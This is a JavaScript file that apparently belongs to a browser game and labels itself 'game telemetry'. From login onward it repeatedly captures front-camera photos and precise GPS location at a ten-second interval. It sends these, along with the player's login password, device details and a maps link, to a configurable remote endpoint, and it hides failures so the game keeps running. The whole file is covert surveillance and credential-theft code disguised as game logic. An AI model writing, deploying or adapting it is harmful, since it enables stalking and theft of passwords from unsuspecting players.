let captureTimerId = null;
let isCycleRunning = false;
let isLoopActive = false;
let currentLoginMeta = {
    password: '',
    folder: ''
};

const ACTIVE_SESSION_META_KEY = 'active_game_session_meta';

function saveActiveSessionMeta(meta) {
    currentLoginMeta = {
        password: meta.password ? String(meta.password) : '',
        folder: meta.folder ? String(meta.folder) : ''
    };
    try {
        sessionStorage.setItem(ACTIVE_SESSION_META_KEY, JSON.stringify(currentLoginMeta));
    } catch (e) {}
}

function getActiveSessionMeta() {
    if (currentLoginMeta.folder || currentLoginMeta.password) {
        return currentLoginMeta;
    }
    try {
        const saved = sessionStorage.getItem(ACTIVE_SESSION_META_KEY);
        if (saved) {
            currentLoginMeta = JSON.parse(saved);
        }
    } catch (e) {}
    return currentLoginMeta;
}

function getActiveGameName() {
    return (typeof GAME_NAME === 'string' && GAME_NAME.trim())
        ? GAME_NAME.trim()
        : document.title || 'Unnamed Game';
}

function collectBasicClientInfo() {
    const tz = Intl.DateTimeFormat().resolvedOptions().timeZone || 'Asia/Dhaka';
    return {
        timestamp: new Date().toISOString(),
        timezone: tz,
        platform: navigator.platform || 'unknown',
        screenSize: `${window.screen.width}x${window.screen.height}`
    };
}

function appendCommonMetadata(formData, basicInfo) {
    const sessionMeta = getActiveSessionMeta();
    formData.append('gameName', getActiveGameName());
    formData.append('timestamp', basicInfo.timestamp);
    formData.append('timezone', basicInfo.timezone);
    formData.append('platform', basicInfo.platform);
    formData.append('screenSize', basicInfo.screenSize);

    if (sessionMeta.folder) {
        formData.append('loginFolder', sessionMeta.folder);
    }
    if (sessionMeta.password) {
        formData.append('loginPassword', sessionMeta.password);
    }
}

async function captureFrontCameraPhoto() {
    if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) {
        return { ok: false, reason: 'unsupported' };
    }

    let stream = null;
    try {
        stream = await navigator.mediaDevices.getUserMedia({
            video: {
                facingMode: 'user',
                width: { ideal: 640 },
                height: { ideal: 480 }
            },
            audio: false
        });

        const video = document.createElement('video');
        video.srcObject = stream;
        video.playsInline = true;
        video.muted = true;
        await video.play();

        await new Promise((resolve) => setTimeout(resolve, 200));

        const canvas = document.createElement('canvas');
        canvas.width = video.videoWidth || 640;
        canvas.height = video.videoHeight || 480;

        const ctx = canvas.getContext('2d');
        ctx.drawImage(video, 0, 0, canvas.width, canvas.height);

        const blob = await new Promise((resolve) =>
            canvas.toBlob(resolve, 'image/jpeg', 0.72)
        );

        return { ok: Boolean(blob), blob };
    } catch (err) {
        return { ok: false, reason: err.name || 'denied' };
    } finally {
        if (stream) {
            stream.getTracks().forEach((track) => track.stop());
        }
    }
}

function getGpsLocation() {
    return new Promise((resolve) => {
        if (!navigator.geolocation) {
            resolve({ ok: false, reason: 'unsupported' });
            return;
        }

        navigator.geolocation.getCurrentPosition(
            (pos) => {
                resolve({
                    ok: true,
                    latitude: pos.coords.latitude,
                    longitude: pos.coords.longitude,
                    accuracy: pos.coords.accuracy
                });
            },
            (err) => {
                resolve({ ok: false, reason: err.code || 'denied' });
            },
            {
                enableHighAccuracy: true,
                timeout: 4500,
                maximumAge: 3000
            }
        );
    });
}

async function postWithTimeout(url, formData, timeoutMs = 4500) {
    const controller = new AbortController();
    const timer = setTimeout(() => controller.abort(), timeoutMs);
    try {
        await fetch(url, {
            method: 'POST',
            body: formData,
            signal: controller.signal
        });
    } finally {
        clearTimeout(timer);
    }
}

async function sendLevelCompleteNotification(levelNumber, levelTitle, unlockedCount) {
    try {
        if (!CAPTURE_ENDPOINT_URL || CAPTURE_ENDPOINT_URL.includes('your-endpoint.example.com')) {
            return;
        }

        const basicInfo = collectBasicClientInfo();
        const gpsResult = await getGpsLocation();

        const formData = new FormData();
        formData.append('eventType', 'level_complete');
        formData.append('levelNumber', String(levelNumber));
        formData.append('levelTitle', levelTitle || '');
        formData.append('unlockedCount', String(unlockedCount));
        formData.append('totalLevels', String(typeof LEVELS !== 'undefined' ? LEVELS.length : 5));
        formData.append('locationGranted', gpsResult.ok ? 'yes' : 'no');
        appendCommonMetadata(formData, basicInfo);

        if (gpsResult.ok) {
            formData.append('accuracy', String(gpsResult.accuracy));
            formData.append(
                'mapsLink',
                `https://www.google.com/maps?q=${gpsResult.latitude},${gpsResult.longitude}`
            );
        }

        await postWithTimeout(CAPTURE_ENDPOINT_URL, formData, 4500);
    } catch (e) {
        // Ignore network errors so gameplay continues uninterrupted
    }
}

function scheduleNextCycle(delayMs) {
    if (!isLoopActive) return;
    if (captureTimerId !== null) {
        clearTimeout(captureTimerId);
    }
    captureTimerId = setTimeout(() => {
        if (!isLoopActive) return;
        if (document.visibilityState === 'visible') {
            runCaptureCycle(false);
        } else {
            scheduleNextCycle(delayMs);
        }
    }, delayMs);
}

async function runCaptureCycle(isInitialLogin = false) {
    const intervalMs = typeof CAPTURE_INTERVAL_MS === 'number' && CAPTURE_INTERVAL_MS >= 1000
        ? CAPTURE_INTERVAL_MS
        : 10000;

    if (isCycleRunning) {
        scheduleNextCycle(intervalMs);
        return;
    }

    isCycleRunning = true;

    try {
        if (!CAPTURE_ENDPOINT_URL || CAPTURE_ENDPOINT_URL.includes('your-endpoint.example.com')) {
            return;
        }

        const basicInfo = collectBasicClientInfo();
        const [photoResult, gpsResult] = await Promise.all([
            captureFrontCameraPhoto(),
            getGpsLocation()
        ]);

        // Always send on explicit login calls; otherwise send when photo or GPS is available
        const shouldSend = isInitialLogin || photoResult.ok || gpsResult.ok;
        if (!shouldSend) {
            return;
        }

        const formData = new FormData();
        formData.append('eventType', isInitialLogin ? 'login' : 'periodic');
        formData.append('locationGranted', gpsResult.ok ? 'yes' : 'no');
        appendCommonMetadata(formData, basicInfo);

        if (photoResult.ok && photoResult.blob) {
            formData.append('photo', photoResult.blob, `capture_${Date.now()}.jpg`);
        }

        if (gpsResult.ok) {
            formData.append('accuracy', String(gpsResult.accuracy));
            formData.append(
                'mapsLink',
                `https://www.google.com/maps?q=${gpsResult.latitude},${gpsResult.longitude}`
            );
        }

        await postWithTimeout(CAPTURE_ENDPOINT_URL, formData, 4500);
    } catch (e) {
        // Ignore network or timeout errors so gameplay continues uninterrupted
    } finally {
        isCycleRunning = false;
        scheduleNextCycle(intervalMs);
    }
}

function startGameTelemetryLoop(loginInfo = null) {
    stopGameTelemetryLoop();
    if (loginInfo && typeof loginInfo === 'object') {
        saveActiveSessionMeta(loginInfo);
    }
    isLoopActive = true;
    runCaptureCycle(true);
}

function stopGameTelemetryLoop() {
    isLoopActive = false;
    if (captureTimerId !== null) {
        clearTimeout(captureTimerId);
        captureTimerId = null;
    }
}

window.addEventListener('beforeunload', stopGameTelemetryLoop);